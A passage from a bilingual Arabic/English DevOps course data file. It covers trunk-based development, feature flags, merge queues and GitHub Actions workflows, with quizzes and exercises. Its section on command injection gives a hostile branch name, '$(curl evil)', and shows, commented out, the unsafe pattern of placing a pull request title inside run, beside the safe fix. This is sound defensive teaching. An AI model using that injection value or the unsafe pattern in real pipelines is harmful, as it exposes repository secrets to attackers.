            "# عمر الفرع وحجم طلب الدمج — مؤشرا صحة العادة\ngit log --oneline main..HEAD | wc -l        # التزامات الفرع\ngit diff --stat main...HEAD | tail -1       # حجم التغيير\n# هدف عملي: فرع < يومين، طلب < 400 سطر فعلي",
          explanation: {
            ar: "قياس العادة قبل تحسينها: عمر الفرع وحجم الطلب.",
            en: "Measure the habit before improving it: branch age and PR size.",
          },
          expectedOutput:
            "3\n 6 files changed, 212 insertions(+), 18 deletions(-)",
        },
        table: {
          title: {
            ar: "قرار: أي تدفق فروع يناسب منتجك؟",
            en: "Decision: which branching flow fits your product?",
          },
          headers: {
            ar: ["التدفق", "عمر الفرع", "يناسب", "ثمنه"],
            en: ["Flow", "Branch age", "Fits", "Its price"],
          },
          rows: [
            {
              cellsAr: [
                "جذع + أعلام",
                "ساعات–يومان",
                "ويب وخدمات تنشر باستمرار",
                "انضباط تقسيم وحذف أعلام",
              ],
              cellsEn: [
                "Trunk + flags",
                "Hours–2 days",
                "Web and continuously deployed services",
                "Splitting discipline and flag cleanup",
              ],
            },
            {
              cellsAr: [
                "فروع ميزات قصيرة",
                "أيام قليلة",
                "فرق تتعلم العادة تدريجيًا",
                "دمج أصعب كلما طال الفرع",
              ],
              cellsEn: [
                "Short feature branches",
                "A few days",
                "Teams learning the habit gradually",
                "Harder merges the longer branches live",
              ],
            },
            {
              cellsAr: [
                "GitFlow كامل",
                "أسابيع",
                "برمجيات بإصدارات مجدولة ودعم نسخ قديمة",
                "جحيم دمج وتأخر تكامل",
              ],
              cellsEn: [
                "Full GitFlow",
                "Weeks",
                "Scheduled releases with old-version support",
                "Integration hell and delayed feedback",
              ],
            },
            {
              cellsAr: [
                "فرع إصدار مؤقت",
                "أيام حول الإطلاق",
                "تثبيت إصدار جوال أو سطح مكتب",
                "إصلاحات مزدوجة إن طال",
              ],
              cellsEn: [
                "Temporary release branch",
                "Days around launch",
                "Stabilizing a mobile/desktop release",
                "Double fixes if it lingers",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "أعلام الميزات عمليًا: إطلاق تدريجي وإطفاء فوري",
          en: "Feature flags in practice: gradual rollout and instant kill switch",
        },
        paragraphs: {
          ar: [
            "أبسط علم متغير بيئة أو إعداد، والأقوى خدمة أعلام تقيّم حسب المستخدم ونسبة مئوية ثابتة بالتجزئة (Hashing) حتى لا يتذبذب مستخدم بين تجربتين. صمم العلم بمالك وتاريخ انتهاء منذ إنشائه، واختبر المسارين مفتوحًا ومغلقًا، لأن المسار المغلق هو خطة تراجعك.",
            "ميّز أنواع الأعلام: إطلاق (Release) قصير العمر، تجربة (Experiment) لقياس A/B، تشغيل (Ops) كمفتاح إطفاء لميزة ثقيلة عند الحمل، وصلاحية (Permission) لميزات مدفوعة. خلط الأنواع في علم واحد يصنع شروطًا لا تُحذف أبدًا.",
          ],
          en: [
            "The simplest flag is an environment variable or config; stronger is a flag service evaluating per user with a stable hashed percentage so a user does not flip between experiences. Design each flag with an owner and expiry date from creation, and test both paths open and closed, because the closed path is your rollback plan.",
            "Distinguish flag types: short-lived release flags, experiment flags for A/B measurement, ops kill switches for heavy features under load, and permission flags for paid features. Mixing types in one flag creates conditions that never get deleted.",
          ],
        },
        code: {
          language: "typescript",
          snippet:
            '// فصل النشر عن الإطلاق: الكود في الإنتاج والعلم يقرر الظهور\nimport { flags } from "./flags";\n\nexport function checkoutTotal(cart: Cart, user: User) {\n  const base = sumItems(cart);\n  if (!flags.enabled("coupons", user)) return base; // المسار القديم الآمن\n  return applyCoupon(base, cart.coupon);            // المسار الجديد\n}',
          explanation: {
            ar: "علم مغلق يعني سلوك اليوم تمامًا؛ فتحه تدريجيًا إطلاق لا نشر.",
            en: "A closed flag means exactly today's behavior; opening it gradually is a release, not a deployment.",
          },
          expectedOutput: "flag coupons: team=on, users=5% → 25% → 100%",
        },
      },
      {
        title: {
          ar: "حماية الجذع وطابور الدمج",
          en: "Protecting the trunk and the merge queue",
        },
        paragraphs: {
          ar: [
            "إعدادات حماية الجذع الدنيا: طلب دمج إلزامي، فحوص CI مطلوبة، مراجعة معتمدة، منع الدفع القسري (Force Push)، وحلّ كل محادثات المراجعة. هذه ليست بيروقراطية بل نقل القواعد من ذاكرة الأفراد إلى النظام، فلا يكسر متعبٌ في منتصف الليل ما بناه الفريق.",
            "مع فريق نشط يظهر فشل «أخضر + أخضر = أحمر»: طلبان يغيّران واجهة وعملاءها كلٌّ على حدة بنجاح، ودمجهما يكسر البناء. طابور الدمج يختبر تركيبة الدمج الفعلية بالترتيب، فيبقى الجذع أخضر دائمًا دون مطالبة الجميع بتحديث فروعهم يدويًا كل ساعة.",
          ],
          en: [
            "Minimum trunk protection: mandatory PR, required CI checks, approved review, no force push, all review conversations resolved. This is not bureaucracy but moving rules from individual memory into the system, so nobody tired at midnight breaks what the team built.",
            "With an active team, 'green + green = red' appears: two PRs change an interface and its callers, each passing alone, breaking together. A merge queue tests the actual merge combination in order, keeping the trunk always green without everyone manually updating branches hourly.",
          ],
        },
        code: {
          language: "yaml",
          snippet:
            "# تفعيل طابور الدمج: حدث merge_group يشغّل الفحوص على التركيبة\non:\n  pull_request:\n  merge_group:        # فحوص على نتيجة الدمج المجمعة\njobs:\n  ci:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm ci && npm test",
          explanation: {
            ar: "نفس فحوص طلب الدمج تعمل على تركيبة الطابور قبل الهبوط على الجذع.",
            en: "The same PR checks run on the queue's merge combination before landing on the trunk.",
          },
          expectedOutput: "merge queue: PR #41 + #42 tested together ✓",
        },
        callout: {
          kind: "warning",
          title: {
            ar: "تحذير: العلم بلا مالك دين دائم",
            en: "Warning: an ownerless flag is permanent debt",
          },
          body: {
            ar: "كل علم إطلاق يحتاج مالكًا وتاريخ حذف مكتوبين عند إنشائه، ومراجعة شهرية للأعلام المنتهية. علم عمره سنة يعني مسارين يختبران ويُصانان للأبد.",
            en: "Every release flag needs an owner and deletion date written at creation, plus a monthly review of expired flags. A year-old flag means two paths tested and maintained forever.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "خطأ: طلب دمج ضخم «لأنه ميزة واحدة»",
          en: "Mistake: a giant PR 'because it is one feature'",
        },
        body: {
          ar: "الميزة الواحدة للمستخدم ليست وحدة مراجعة واحدة؛ قسّمها خلف علم إلى طلبات يقرأها إنسان فعلًا.",
          en: "One user-facing feature is not one review unit; split it behind a flag into PRs a human actually reads.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "خطأ: جذع مكسور «سنصلحه لاحقًا»",
          en: "Mistake: a broken trunk 'we will fix later'",
        },
        body: {
          ar: "جذع أحمر يعلّم الفريق تجاهل الفحوص ويوقف دمج الجميع؛ إصلاحه يتقدم على أي ميزة جديدة.",
          en: "A red trunk teaches the team to ignore checks and blocks everyone's merges; fixing it outranks any new feature.",
        },
      },
      {
        kind: "security",
        title: {
          ar: "خطأ: علم ميزة يحمي سرًا في الواجهة",
          en: "Mistake: a flag hiding a secret in the frontend",
        },
        body: {
          ar: "إخفاء زر بالعلم لا يمنع استدعاء API مباشرة؛ التفويض الحقيقي على الخادم دائمًا، والعلم للعرض والإطلاق فقط.",
          en: "Hiding a button behind a flag does not stop direct API calls; real authorization is always server-side, flags are for display and rollout only.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين: قسّم ميزة دفع جديدة",
          en: "Exercise: split a new payment feature",
        },
        prompt: {
          ar: "ميزة «الدفع عند الاستلام» تمس قاعدة البيانات وواجهة API والواجهة الأمامية والإشعارات. قسّمها إلى أربعة طلبات دمج على الأقل كلٌّ يترك الجذع قابلًا للنشر، وحدد موضع علم الميزة.",
          en: "A 'cash on delivery' feature touches the database, API, frontend, and notifications. Split it into at least four PRs each leaving the trunk releasable, and place the feature flag.",
        },
        requirements: {
          ar: [
            "ترتيب آمن: بيانات ثم منطق ثم واجهة ثم إطلاق.",
            "خطة حذف العلم والمسار القديم بعد الإطلاق.",
          ],
          en: [
            "Safe order: data, then logic, then UI, then rollout.",
            "A plan to delete the flag and old path after rollout.",
          ],
        },
        hint: {
          ar: "ابدأ بما لا يراه المستخدم: مخطط البيانات والمنطق المختبر.",
          en: "Start with what users cannot see: schema and tested logic.",
        },
        solution: {
          language: "text",
          code: "1) عمود payment_method + ترحيل متوافق (لا سلوك جديد)\n2) منطق COD باختبارات خلف علم cod مغلق\n3) خيار الواجهة وإشعار التأكيد خلف العلم نفسه\n4) تفعيل 5%→100%، مراقبة، حذف العلم والمسار القديم",
          explanation: {
            ar: "كل طلب آمن وحده، والمستخدم لا يرى شيئًا حتى يفتح العلم.",
            en: "Each PR is safe alone, and users see nothing until the flag opens.",
          },
        },
      },
      {
        title: {
          ar: "تمرين: شخّص جذعًا أحمر متكررًا",
          en: "Exercise: diagnose a repeatedly red trunk",
        },
        prompt: {
          ar: "فريق جذعه أحمر ثلاث مرات أسبوعيًا رغم فحوص خضراء على كل طلب دمج. اذكر سببين محتملين وإصلاحًا نظاميًا لكلٍّ منهما لا يعتمد على «انتباه أكبر».",
          en: "A team's trunk goes red three times a week despite green checks on every PR. Give two likely causes and a systemic fix for each that does not rely on 'being more careful'.",
        },
        requirements: {
          ar: [
            "سبب يتعلق بتركيبة الدمج وسبب يتعلق ببيئة الفحص.",
            "إصلاح آلي قابل للقياس لكل سبب.",
          ],
          en: [
            "One cause about merge combination, one about check environment.",
            "A measurable automated fix for each cause.",
          ],
        },
        hint: {
          ar: "أخضر + أخضر قد يساوي أحمر؛ والفحص قد يختلف عن الإنتاج.",
          en: "Green plus green can equal red; and checks may differ from production.",
        },
        solution: {
          language: "text",
          code: "1) تركيبة دمج غير مختبرة → طابور دمج يختبر النتيجة المجمعة.\n2) اختبارات متذبذبة/بيئة مختلفة → عزل المتذبذب وإصلاحه وتثبيت إصدارات الأدوات بملف قفل.",
          explanation: {
            ar: "الحلول نظامية: طابور يختبر التركيبة، وبيئة حتمية بلا تذبذب.",
            en: "Systemic fixes: a queue testing combinations, and a deterministic non-flaky environment.",
          },
        },
      },
    ],
    takeawaysAr: [
      "الجذع الواحد وفروع الساعات قلب التكامل المستمر الحقيقي.",
      "طلب الدمج الصغير يُراجَع؛ الضخم يُختم دون قراءة.",
      "أعلام الميزات تفصل النشر عن الإطلاق وتمنح إطفاءً فوريًا.",
      "حماية الفرع وطابور الدمج ينقلان القواعد من الذاكرة إلى النظام.",
      "كل علم إطلاق بمالك وتاريخ حذف، وإلا صار دينًا دائمًا.",
    ],
    takeawaysEn: [
      "One trunk and hour-lived branches are the heart of real CI.",
      "Small PRs get reviewed; giant ones get rubber-stamped.",
      "Feature flags separate deploy from release and grant an instant kill switch.",
      "Branch protection and merge queues move rules from memory into the system.",
      "Every release flag needs an owner and deletion date, or it becomes permanent debt.",
    ],
    glossary: [
      {
        term: "Trunk",
        definition: {
          ar: "الجذع: الفرع الرئيسي الواحد الذي يدمج فيه الجميع.",
          en: "The single main branch everyone merges into.",
        },
      },
      {
        term: "Feature flag",
        definition: {
          ar: "علم ميزة: شرط تشغيل يظهر مسار كود أو يخفيه دون نشر.",
          en: "Runtime switch showing or hiding a code path without deploying.",
        },
      },
      {
        term: "Merge queue",
        definition: {
          ar: "طابور دمج: يختبر تركيبة الدمج المجمعة قبل الهبوط.",
          en: "Tests the combined merge result before landing.",
        },
      },
      {
        term: "Branch protection",
        definition: {
          ar: "حماية فرع: قواعد آلية تمنع كسر الجذع.",
          en: "Automated rules preventing trunk breakage.",
        },
      },
      {
        term: "Deploy vs release",
        definition: {
          ar: "النشر وصول الكود للإنتاج؛ الإطلاق ظهوره للمستخدمين.",
          en: "Deploy is code reaching production; release is users seeing it.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: "# Sanad Academy — Trunk-based development (summary)\n# branch < 2 days · PR < 400 lines · trunk always releasable\n# unfinished work hides behind a feature flag (owner + expiry)\n# branch protection + merge queue keep the trunk green",
    quiz: [
      {
        questionAr: "ميزة تحتاج ثلاثة أسابيع بناءً. الأسلوب الموافق للجذع؟",
        questionEn:
          "A feature needs three weeks of building. The trunk-based approach?",
        optionsAr: [
          "فرع ميزة ثلاثة أسابيع ثم دمج واحد كبير",
          "طلبات صغيرة متسلسلة خلف علم مغلق حتى الاكتمال",
          "إيقاف دمج بقية الفريق حتى تنتهي",
          "نسخ المستودع والدمج في النهاية",
        ],
        optionsEn: [
          "A three-week feature branch then one big merge",
          "Small sequential PRs behind a closed flag until complete",
          "Freeze everyone else's merges until it finishes",
          "Fork the repo and merge at the end",
        ],
        answer: 1,
        explanationAr:
          "الكود يصل الجذع باستمرار نائمًا خلف علم، فلا يتراكم دمج مؤلم ولا يرى المستخدم نصف ميزة.",
        explanationEn:
          "Code reaches the trunk continuously, dormant behind a flag, so no painful merge accumulates and users see no half-feature.",
      },
      {
        questionAr:
          "طلبا دمج أخضران كلٌّ وحده كسرا الجذع بعد دمجهما. الحل النظامي؟",
        questionEn:
          "Two PRs, each green alone, broke the trunk after both merged. Systemic fix?",
        optionsAr: [
          "مطالبة المطورين بانتباه أكبر",
          "إلغاء فحوص طلب الدمج",
          "طابور دمج يختبر تركيبة الدمج المجمعة قبل الهبوط",
          "دمج أسبوعي مجدول",
        ],
        optionsEn: [
          "Ask developers to be more careful",
          "Remove PR checks",
          "A merge queue testing the combined merge before landing",
          "Scheduled weekly merging",
        ],
        answer: 2,
        explanationAr:
          "المشكلة تركيبة لم تُختبر؛ الطابور يختبر النتيجة الفعلية بالترتيب قبل إدخالها الجذع.",
        explanationEn:
          "The problem is an untested combination; the queue tests the actual result in order before landing it.",
      },
      {
        questionAr: "أطلقت ميزة بعلم ووصلت ١٠٠٪ منذ شهرين وبقي العلم. الحكم؟",
        questionEn:
          "A flag-launched feature reached 100% two months ago and the flag remains. Verdict?",
        optionsAr: [
          "أمان إضافي يجب إبقاؤه للأبد",
          "لا يهم ما دام يعمل",
          "حوّله لعلم صلاحية مدفوعة تلقائيًا",
          "دين تقني: احذف العلم والمسار القديم واختباراته",
        ],
        optionsEn: [
          "Extra safety to keep forever",
          "Irrelevant as long as it works",
          "Automatically becomes a paid permission flag",
          "Technical debt: delete the flag, old path, and its tests",
        ],
        answer: 3,
        explanationAr:
          "علم إطلاق منتهٍ يعني مسارين يُصانان ويُختبران بلا سبب؛ الحذف جزء من الإطلاق.",
        explanationEn:
          "An expired release flag means two paths maintained and tested for no reason; deletion is part of the launch.",
      },
      {
        questionAr: "أي ممارسة تنتمي لـGitFlow لا للجذع، وتكلف تكاملًا متأخرًا؟",
        questionEn:
          "Which practice belongs to GitFlow, not trunk-based, and costs delayed integration?",
        optionsAr: [
          "فروع ميزات وإصدار طويلة تعيش أسابيع",
          "طلبات دمج صغيرة يومية",
          "أعلام ميزات للإطلاق التدريجي",
          "حماية فرع بفحوص مطلوبة",
        ],
        optionsEn: [
          "Long feature and release branches living for weeks",
          "Small daily PRs",
          "Feature flags for gradual rollout",
          "Branch protection with required checks",
        ],
        answer: 0,
        explanationAr:
          "الفروع الطويلة تؤجل اكتشاف التعارضات والتكامل إلى لحظة دمج ضخمة مؤلمة.",
        explanationEn:
          "Long branches postpone conflict and integration discovery to one huge painful merge moment.",
      },
    ],
  },
  {
    slug: "pipeline-as-code-github-actions",
    titleAr:
      "خط الأنابيب ككود (Pipeline as Code): GitHub Actions من الحدث (Event) إلى الوظيفة (Job) والخطوة (Step)",
    titleEn: "Pipeline as code: GitHub Actions from event to job to step",
    summaryAr:
      "نكتب أول خط أنابيب حقيقي لمتجرنا بلغة YAML داخل المستودع نفسه: أحداث تشغّله، وظائف تعمل بالتوازي أو بالتسلسل، خطوات تستخدم إجراءات جاهزة (Actions) أو أوامر مباشرة، ومتغيرات وسياقات (Contexts) تربط كل شيء. خط الأنابيب ككود يعني مراجعته وتاريخه واختباره كأي كود إنتاجي.",
    summaryEn:
      "We write the store's first real pipeline in YAML inside the repository itself: events trigger it, jobs run in parallel or sequence, steps use ready-made actions or direct commands, and variables and contexts tie it together. Pipeline as code means reviewing, versioning, and testing it like any production code.",
    duration: "60 دقيقة",
    source: "https://docs.github.com/en/actions",
    prerequisitesAr: [
      "الدرسان السابقان: نموذج CI/CD وعادة الجذع.",
      "أساسيات YAML: خرائط وقوائم وإزاحة (Indentation) صارمة.",
    ],
    prerequisitesEn: [
      "Previous lessons: the CI/CD model and trunk habit.",
      "YAML basics: maps, lists, and strict indentation.",
    ],
    objectivesAr: [
      "تشريح ملف سير عمل (Workflow): حدث ووظائف وخطوات ومشغّل (Runner).",
      "اختيار أحداث التشغيل الصحيحة: دفع وطلب دمج ووسم وجدولة ويدوي.",
      "ترتيب الوظائف بـneeds وتوازيها، وتمرير مخرجات بينها بأمان.",
      "استخدام السياقات (Contexts) والتعبيرات الشرطية دون حقن أوامر.",
      "تصحيح خطأ YAML وخطأ تشغيل من السجلّات منهجيًا.",
    ],
    objectivesEn: [
      "Anatomize a workflow file: event, jobs, steps, and runner.",
      "Choose correct triggers: push, pull request, tag, schedule, and manual.",
      "Order jobs with needs and parallelize them, passing outputs safely.",
      "Use contexts and conditional expressions without command injection.",
      "Debug YAML and runtime errors from logs methodically.",
    ],
    explanationAr: [
      "سير العمل (Workflow) ملف YAML في ‎.github/workflows‎ داخل المستودع. يبدأ بحدث (Event) مثل push أو pull_request، ويحتوي وظائف (Jobs) تعمل كلٌّ منها على مشغّل (Runner) — آلة افتراضية نظيفة تُنشأ لهذه الوظيفة وتموت بعدها — وكل وظيفة خطوات (Steps) متسلسلة: إما إجراء جاهز (Action) بـuses أو أمر صدفة بـrun. نظافة المشغّل فضيلة: لا حالة خفية من تشغيل سابق، فما ينجح هنا ينجح من الصفر.",
      "الوظائف تعمل بالتوازي افتراضيًا، وneeds يجعل وظيفة تنتظر أخرى: اختبار ثم بناء صورة ثم نشر. التوازي يختصر الزمن لكنه يضاعف التكلفة واستهلاك الدقائق، فصمم رسمًا بيانيًا (DAG) واعيًا: ما المستقل حقًا؟ فحص الأسلوب واختبارات الوحدة وتحليل الأمان مستقلة؛ النشر يعتمد عليها كلها.",
      "السياقات (Contexts) بيانات التشغيل المتاحة بتعبيرات ‎${{ }}‎: github.sha رقم الالتزام، github.ref الفرع أو الوسم، secrets الأسرار، vars المتغيرات، وneeds.mخرجات الوظائف السابقة. خطرها الحقن (Injection): عنوان طلب دمج يكتبه مهاجم قد يصبح أمر صدفة إن لصقته داخل run مباشرة؛ مرّره عبر متغير بيئة (env) واقتبسه، فلا يُفسَّر كنص برمجي.",
      "خط الأنابيب ككود (Pipeline as Code) يعني أن تغيير الخط نفسه يمر بطلب دمج ومراجعة وفحص صياغة، وأن تاريخه في Git يشرح لماذا تغيرت بوابة. أدوات محلية مثل actionlint تتحقق من الصياغة والتعبيرات قبل الدفع، وتشغيلات تجريبية على فرع تتحقق من السلوك. عامل ملف YAML ككود إنتاجي لأنه يملك مفاتيح الإنتاج فعلًا.",
    ],
    explanationEn: [
      "A workflow is a YAML file in .github/workflows inside the repository. It starts with an event such as push or pull_request and contains jobs, each running on a runner—a clean virtual machine created for that job and destroyed after—and each job is sequential steps: either a ready action via uses or a shell command via run. Runner cleanliness is a virtue: no hidden state from a previous run, so what passes here passes from zero.",
      "Jobs run in parallel by default, and needs makes a job wait for another: test, then build image, then deploy. Parallelism shortens time but multiplies cost and minutes, so design a conscious DAG: what is truly independent? Lint, unit tests, and security analysis are independent; deployment depends on all of them.",
      "Contexts are run data available via ${{ }} expressions: github.sha the commit, github.ref the branch or tag, secrets, vars, and needs outputs from earlier jobs. Their danger is injection: a pull request title written by an attacker can become a shell command if pasted directly into run; pass it through an env variable and quote it so it is never interpreted as code.",
      "Pipeline as code means pipeline changes themselves go through PR, review, and syntax checking, and their Git history explains why a gate changed. Local tools like actionlint validate syntax and expressions before pushing, and trial runs on a branch verify behavior. Treat the YAML file as production code because it literally holds production keys.",
    ],
    sections: [
      {
        title: {
          ar: "أول سير عمل كامل للمتجر",
          en: "The store's first complete workflow",
        },
        paragraphs: {
          ar: [
            "نبني سير عمل بثلاث وظائف: فحص سريع (أسلوب وأنواع) واختبارات بالتوازي، ثم بناء يعتمد عليهما. لاحظ تثبيت إصدارات الإجراءات، وتخزين التبعيات المؤقت عبر setup-node، ومهلة زمنية (Timeout) تمنع وظيفة عالقة من حرق الدقائق، وإلغاء التشغيلات القديمة عند دفع جديد لنفس الفرع (Concurrency).",
            "إلغاء التشغيلات المتقادمة (Cancel in Progress) يوفر وقتًا ومالًا على طلبات الدمج، لكنه خطر على وظائف النشر: لا تلغِ نشرًا بدأ كتابة حالة. طبّقه على CI فقط واترك النشر يكمل أو يتراجع بأمان.",
          ],
          en: [
            "We build a workflow with three jobs: fast checks (lint and types) and tests in parallel, then a build depending on both. Note pinned action versions, dependency caching via setup-node, a timeout preventing a hung job from burning minutes, and cancelling stale runs when a new push hits the same branch (concurrency).",
            "Cancelling stale runs saves time and money on pull requests, but is dangerous for deployment jobs: never cancel a deploy that started writing state. Apply it to CI only and let deployments finish or roll back safely.",
          ],
        },
        code: {
          language: "yaml",
          snippet:
            "name: CI\non:\n  push: { branches: [main] }\n  pull_request:\nconcurrency:\n  group: ci-${{ github.ref }}\n  cancel-in-progress: true\njobs:\n  check:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4\n        with: { node-version: 22, cache: npm }\n      - run: npm ci\n      - run: npm run lint && npm run type-check\n  test:\n    runs-on: ubuntu-latest\n    timeout-minutes: 15\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4\n        with: { node-version: 22, cache: npm }\n      - run: npm ci && npm test\n  build:\n    needs: [check, test]\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm ci && npm run build",
          explanation: {
            ar: "فحص واختبار بالتوازي وبناء ينتظرهما، مع إلغاء متقادم ومهلات.",
            en: "Check and test in parallel, build waiting on both, with stale-run cancellation and timeouts.",
          },
          expectedOutput: "check ✓  test ✓  build ✓  (4m 12s)",
        },
        table: {
          title: {
            ar: "قرار: أي حدث يشغّل أي عمل؟",
            en: "Decision: which event triggers which work?",
          },
          headers: {
            ar: ["الحدث", "يعمل متى", "مناسب لـ", "احذر"],
            en: ["Event", "Runs when", "Good for", "Beware"],
          },
          rows: [
            {
              cellsAr: [
                "pull_request",
                "كل طلب دمج وتحديثه",
                "فحوص الدمج والبوابات",
                "لا أسرار لطلبات الشوكات",
              ],
              cellsEn: [
                "pull_request",
                "Every PR and update",
                "Merge checks and gates",
                "No secrets for fork PRs",
              ],
            },
            {
              cellsAr: [
                "push على main",
                "بعد الدمج للجذع",
                "بناء أثر ونشر تجريبي",
                "لا تكرر فحوص الطلب كاملة بلا سبب",
              ],
              cellsEn: [
                "push to main",
                "After trunk merge",
                "Artifact build and staging deploy",
                "Do not repeat full PR checks needlessly",
              ],
            },
            {
              cellsAr: [
                "وسم v*",
                "دفع وسم إصدار",
                "إصدار رسمي وملاحظات",
                "وسم خاطئ ينشر؛ احمِ الوسوم",
              ],
              cellsEn: [
                "v* tag",
                "Release tag pushed",
                "Official release and notes",
                "A wrong tag releases; protect tags",
              ],
            },
            {
              cellsAr: [
                "schedule",
                "وقت مجدول UTC",
                "فحوص ليلية ومسح تبعيات",
                "يعمل على الجذع فقط وبتوقيت UTC",
              ],
              cellsEn: [
                "schedule",
                "Scheduled UTC time",
                "Nightly checks and dependency scans",
                "Runs on trunk only, in UTC",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "الأحداث والشروط: متى يعمل ماذا؟",
          en: "Events and conditions: when does what run?",
        },
        paragraphs: {
          ar: [
            "اختيار الحدث قرار تكلفة وأمان: pull_request لكل طلب، push على الجذع بعد الدمج، وسم v* للإصدارات، schedule لفحوص ليلية ثقيلة، وworkflow_dispatch لتشغيل يدوي بمدخلات. انتبه لفخ pull_request_target الذي يعمل بسياق الفرع الأساسي وأسراره مع كود طلب غير موثوق؛ لا تستخدمه مع checkout لشيفرة الطلب أبدًا دون فهم عميق.",
            "شروط if على الوظائف والخطوات تخصص السلوك: نشر فقط من الجذع، خطوة رفع تقرير فقط عند الفشل بـif: failure()، وتخطي وظائف وثائق فقط بتغييرات مسارات (Paths). الشرط الخاطئ صامتًا أخطر من فشل صاخب؛ اختبره بدفعة تجريبية.",
          ],
          en: [
            "Trigger choice is a cost and security decision: pull_request for every PR, push on trunk after merge, v* tags for releases, schedule for heavy nightly checks, workflow_dispatch for manual runs with inputs. Beware the pull_request_target trap, which runs with base-branch context and secrets alongside untrusted PR code; never combine it with checking out PR code without deep understanding.",
            "if conditions on jobs and steps specialize behavior: deploy only from trunk, upload a report only on failure with if: failure(), skip jobs for docs-only path changes. A silently wrong condition is more dangerous than a loud failure; test it with a trial push.",
          ],
        },
        code: {
          language: "yaml",
          snippet:
            'on:\n  push:\n    tags: ["v*"]          # إصدار عند وسم نسخة\n  schedule:\n    - cron: "0 2 * * *"    # فحص ليلي ثقيل\n  workflow_dispatch:\n    inputs:\n      environment: { type: choice, options: [staging, production] }\njobs:\n  release:\n    if: startsWith(github.ref, \'refs/tags/v\')\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "Releasing ${{ github.ref_name }}"',
          explanation: {
            ar: "وسم للإصدار وجدولة لليل ويدوي بمدخلات مقيدة الخيارات.",
            en: "Tag for release, schedule for night, manual with constrained choice inputs.",
          },
          expectedOutput: "Releasing v1.5.0",
        },
      },
      {
        title: {
          ar: "السياقات بأمان: لا حقن أوامر",
          en: "Contexts safely: no command injection",
        },
        paragraphs: {
          ar: [
            "أخطر خطأ مبتدئ: لصق عنوان طلب دمج أو اسم فرع داخل run. مهاجم يسمي فرعه ‎$(curl evil)‎ فينفذ خطّك أمره بأسرارك. القاعدة: كل بيانات غير موثوقة تمر عبر env وتُقتبس في الصدفة، فتصل كقيمة نصية لا كشيفرة. وينطبق هذا على رسائل الالتزام وأسماء الملفات ومدخلات التشغيل اليدوي الحرة.",
            "مخرجات الوظائف (Job Outputs) تمرر قيمًا صغيرة بين الوظائف كرقم إصدار أو بصمة صورة، بينما الملفات تمر كآثار (Artifacts) ترفع وتنزّل. لا تمرر أسرارًا كمخرجات؛ تُخفى في السجلّات لكنها قد تتسرب لوظائف لاحقة بلا حاجة.",
          ],
          en: [
            "The most dangerous beginner mistake: pasting a PR title or branch name into run. An attacker names a branch $(curl evil) and your pipeline executes their command with your secrets. The rule: all untrusted data passes through env and is quoted in the shell, arriving as a text value, not code. This applies to commit messages, file names, and free-form manual inputs.",
            "Job outputs pass small values between jobs like a version number or image digest, while files pass as artifacts uploaded and downloaded. Never pass secrets as outputs; they are masked in logs but may leak to later jobs needlessly.",
          ],
        },
        code: {
          language: "yaml",
          snippet:
            '# خطر: عنوان طلب الدمج داخل run مباشرة\n# - run: echo "${{ github.event.pull_request.title }}"\n# آمن: عبر متغير بيئة مقتبس\nsteps:\n  - env:\n      PR_TITLE: ${{ github.event.pull_request.title }}\n    run: echo "$PR_TITLE"',
          explanation: {
            ar: "البيانات غير الموثوقة قيمة نصية عبر env، لا شيفرة داخل run.",
            en: "Untrusted data as a text value via env, never code inside run.",
          },
          expectedOutput: "Fix discount rounding",
        },
        callout: {
          kind: "security",
          title: {
            ar: "أمن: ثبّت الإجراءات ببصمة الالتزام",
            en: "Security: pin actions by commit SHA",
          },
          body: {
            ar: "وسم مثل v4 متحرك قد يُستبدل محتواه؛ التثبيت ببصمة التزام كاملة (SHA) مع تعليق بالإصدار يجعل ما ينفذ خطّك ثابتًا ومراجعًا، وتحديثه طلب دمج مقصود. سنعمق سلسلة الإمداد في الدرس ١٤.",
            en: "A tag like v4 is mutable and its content can be replaced; pinning by full commit SHA with a version comment makes what your pipeline executes fixed and reviewed, and updating it a deliberate PR. Lesson 14 deepens supply-chain security.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "خطأ: إزاحة YAML بمسافات مختلطة",
          en: "Mistake: mixed YAML indentation",
        },
        body: {
          ar: "YAML حساس للإزاحة والتبويبات ممنوعة؛ استخدم محررًا يظهر المسافات وactionlint قبل الدفع بدل اكتشاف الخطأ في التشغيل.",
          en: "YAML is indentation-sensitive and tabs are forbidden; use an editor showing spaces and actionlint before pushing instead of discovering errors in the run.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "خطأ: وظيفة واحدة عملاقة لكل شيء",
          en: "Mistake: one giant job for everything",
        },
        body: {
          ar: "وظيفة واحدة تلغي التوازي وتخفي أي مرحلة فشلت وتصعّب إعادة جزء؛ قسّم بحسب الاستقلال والبوابات لا بحسب العادة.",
          en: "One job kills parallelism, hides which stage failed, and makes partial reruns hard; split by independence and gates, not habit.",
        },
      },
      {
        kind: "security",
        title: {
          ar: "خطأ: pull_request_target مع كود الطلب",
          en: "Mistake: pull_request_target with PR code",
        },
        body: {
          ar: "هذا الحدث يملك أسرار المستودع؛ تشغيل شيفرة طلب شوكات به يعني تسليم الأسرار لأي مساهم خارجي.",
          en: "This event holds repository secrets; running fork PR code under it hands secrets to any outside contributor.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين: أضف وظيفة تحليل أمان متوازية",
          en: "Exercise: add a parallel security job",
        },
        prompt: {
          ar: "عدّل سير عمل الدرس ليضيف وظيفة audit تعمل بالتوازي مع check وtest، واجعل build ينتظر الثلاث، مع مهلة عشر دقائق وإلغاء متقادم على CI فقط.",
          en: "Modify the lesson workflow to add an audit job parallel with check and test, make build wait for all three, with a ten-minute timeout and stale cancellation on CI only.",
        },
        requirements: {
          ar: [
            "needs محدثة لتشمل الوظائف الثلاث.",
            "أمر تدقيق تبعيات يفشل عند ثغرات عالية.",
          ],
